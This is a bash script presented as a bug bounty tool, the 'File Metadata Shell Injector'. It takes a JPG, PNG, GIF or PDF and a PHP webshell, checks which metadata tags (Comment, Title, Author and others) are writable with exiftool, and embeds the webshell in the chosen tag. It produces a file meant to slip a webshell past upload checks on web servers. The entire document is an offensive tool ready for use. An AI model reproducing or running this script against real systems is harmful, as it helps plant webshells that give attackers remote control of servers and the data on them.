#!/bin/bash
# File Metadata Shell Injector v1.1.1
# Supports: JPG, PNG, GIF, PDF (CreationDate & ModDate removed)
# Author: Bugm1ner

banner() {
    echo -e "\e[95m██████╗ ██╗   ██╗ ██████╗ ███╗   ███╗ ██╗███╗   ██╗███████╗██████╗"
    echo -e "██╔══██╗██║   ██║██╔════╝ ████╗ ████║███║████╗  ██║██╔════╝██╔══██╗"
    echo -e "██████╔╝██║   ██║██║  ███╗██╔████╔██║╚██║██╔██╗ ██║█████╗  ██████╔╝"
    echo -e "██╔══██╗██║   ██║██║   ██║██║╚██╔╝██║ ██║██║╚██╗██║██╔══╝  ██╔══██╗"
    echo -e "██████╔╝╚██████╔╝╚██████╔╝██║ ╚═╝ ██║ ██║██║ ╚████║███████╗██║  ██║"
    echo -e "╚═════╝  ╚═════╝  ╚═════╝ ╚═╝     ╚═╝ ╚═╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝"
    echo -e "              Security Research & Bug Bounty Hunter\e[0m"
}

banner

if [[ "$1" == "-h" || "$1" == "--help" ]]; then
    echo "Usage: $0 <file> <webshell.php>"
    echo "Supported formats: JPG, PNG, GIF, PDF"
    exit 0
fi

if [[ $# -ne 2 ]]; then
    echo "Usage: $0 <file> <webshell.php>"
    exit 1
fi

file="$1"
shell="$2"

if [[ ! -f "$file" || ! -f "$shell" ]]; then
    echo "❌ File not found: $file or $shell"
    exit 1
fi

ext="${file##*.}"
ext="${ext,,}" # lowercase

case "$ext" in
    jpg|jpeg)
        tags=("Comment" "Description" "Title" "Artist" "Software" "Copyright")
        ;;
    png)
        tags=("Comment" "Description" "Title" "Author" "Software")
        ;;
    gif)
        tags=("Comment" "Description" "Author")
        ;;
    pdf)
        tags=("Title" "Author" "Subject" "Keywords" "Creator" "Producer")
        ;;
    *)
        echo "❌ Unsupported file type: $ext"
        exit 1
        ;;
esac

echo -e "\n📄 Existing metadata in the file:"
exiftool "$file"
echo

# Check writable tags
valid_tags=()
echo "Checking which tags are writable..."
for tag in "${tags[@]}"; do
    test_file="${file%.*}_test_${tag}.${ext}"
    exiftool "-${tag}<=${shell}" "$file" -o "$test_file" &>/dev/null
    if [[ $? -eq 0 && ! $(exiftool "$test_file") =~ "not writable" ]]; then
        valid_tags+=("$tag")
    fi
    [[ -f "$test_file" ]] && rm -f "$test_file"
done

if [[ ${#valid_tags[@]} -eq 0 ]]; then
    echo "❌ No writable tags found for this file type."
    exit 1
fi

# Show menu
echo "Select a tag to embed your webshell:"
for i in "${!valid_tags[@]}"; do
    echo "$((i+1))) ${valid_tags[$i]}"
done

while true; do
    read -rp "Enter number: " choice
    if [[ "$choice" =~ ^[0-9]+$ ]] && ((choice >= 1 && choice <= ${#valid_tags[@]})); then
        selected_tag="${valid_tags[$((choice-1))]}"
        output_file="${file%.*}_${selected_tag}.${ext}"
        exiftool "-${selected_tag}<=${shell}" "$file" -o "$output_file"
        echo -e "\n✅ Webshell successfully embedded in $selected_tag -> $output_file"
        break
    else
        echo "❌ Invalid choice, try again."
    fi
done
